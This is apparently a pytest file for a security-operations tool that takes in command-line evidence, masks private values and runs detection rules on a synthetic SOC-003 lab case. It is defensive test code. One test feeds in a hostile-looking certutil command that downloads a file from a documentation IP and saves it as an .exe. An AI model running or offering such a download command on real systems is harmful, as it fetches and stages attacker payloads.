"""P9 step 6a: command-line evidence intake and the SOC-003 lab case."""
import json
from pathlib import Path

import pytest

import command_line_evidence as cle

ROOT = Path(__file__).resolve().parents[1]
PRIVATE = ["Autumn2026!", "jdoe", "svc_backup", "fs-hr01", "203.0.113.50", "update-check.example.net", "nas02", "203.0.113.77"]


def test_raw_private_values_never_leave_the_intake():
    case = cle.load_soc003_events()
    text = json.dumps(case)
    for value in PRIVATE:
        assert value not in text, value
    assert "[SECRET_1]" in text and "[USER_1]" in text and "[HOST_1]" in text and "[IP_1]" in text


def test_rules_run_on_the_raw_line_and_keep_author_attribution():
    one = cle.ingest_command_line("certutil.exe -urlcache -split -f http://203.0.113.50/a.txt C:\\Temp\\a.exe")
    assert one["rule_matches"] and all(m["author"] and m["title"] and m["id"] for m in one["rule_matches"])
    assert "203.0.113.50" not in json.dumps(one)
    assert set(one) == {"command_line", "masked_counts", "rule_matches"}


def test_soc003_shape_and_expected_rule_signal():
    case = cle.load_soc003_events()
    assert case["alert_id"] == "SOC-003" and case["synthetic"] is True and len(case["events"]) == 12
    hits = {e["event_id"]: bool(e["rule_matches"]) for e in case["events"]}
    assert all(hits[e] for e in ("PR-003", "PR-004", "PR-005", "PR-006", "PR-007", "PR-010"))
    assert not any(hits[e] for e in ("PR-001", "PR-002", "PR-008", "PR-009"))
    assert not hits["PR-011"] and not hits["PR-012"]  # attack-like lines the public rules miss
    assert case["rules_source"]["commit"].startswith("552f3fee")


def test_soc003_lines_are_not_in_any_p9_test_set():
    raw = {e["command_line"] for e in json.loads(cle.SOC003_CASE.read_text(encoding="utf-8"))["events"]}
    for name in ("dataset_dev.json", "dataset_holdout.json"):
        items = json.loads((ROOT / "evaluations" / "p9" / name).read_text(encoding="utf-8"))["items"]
        assert not raw & {i["line"] for i in items}


@pytest.mark.parametrize("bad", ["", "a" * 1001, "cmd\n/c x"])
def test_unusable_lines_are_refused(bad):
    with pytest.raises(cle.CommandLineEvidenceError):
        cle.ingest_command_line(bad)


def test_case_file_limits_are_enforced(tmp_path, monkeypatch):
    data = json.loads(cle.SOC003_CASE.read_text(encoding="utf-8"))
    data["events"] = data["events"] * 2
    path = tmp_path / "case.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    monkeypatch.setattr(cle, "SOC003_CASE", path)
    with pytest.raises(cle.CommandLineEvidenceError, match="1 to 12"):
        cle.load_soc003_events()
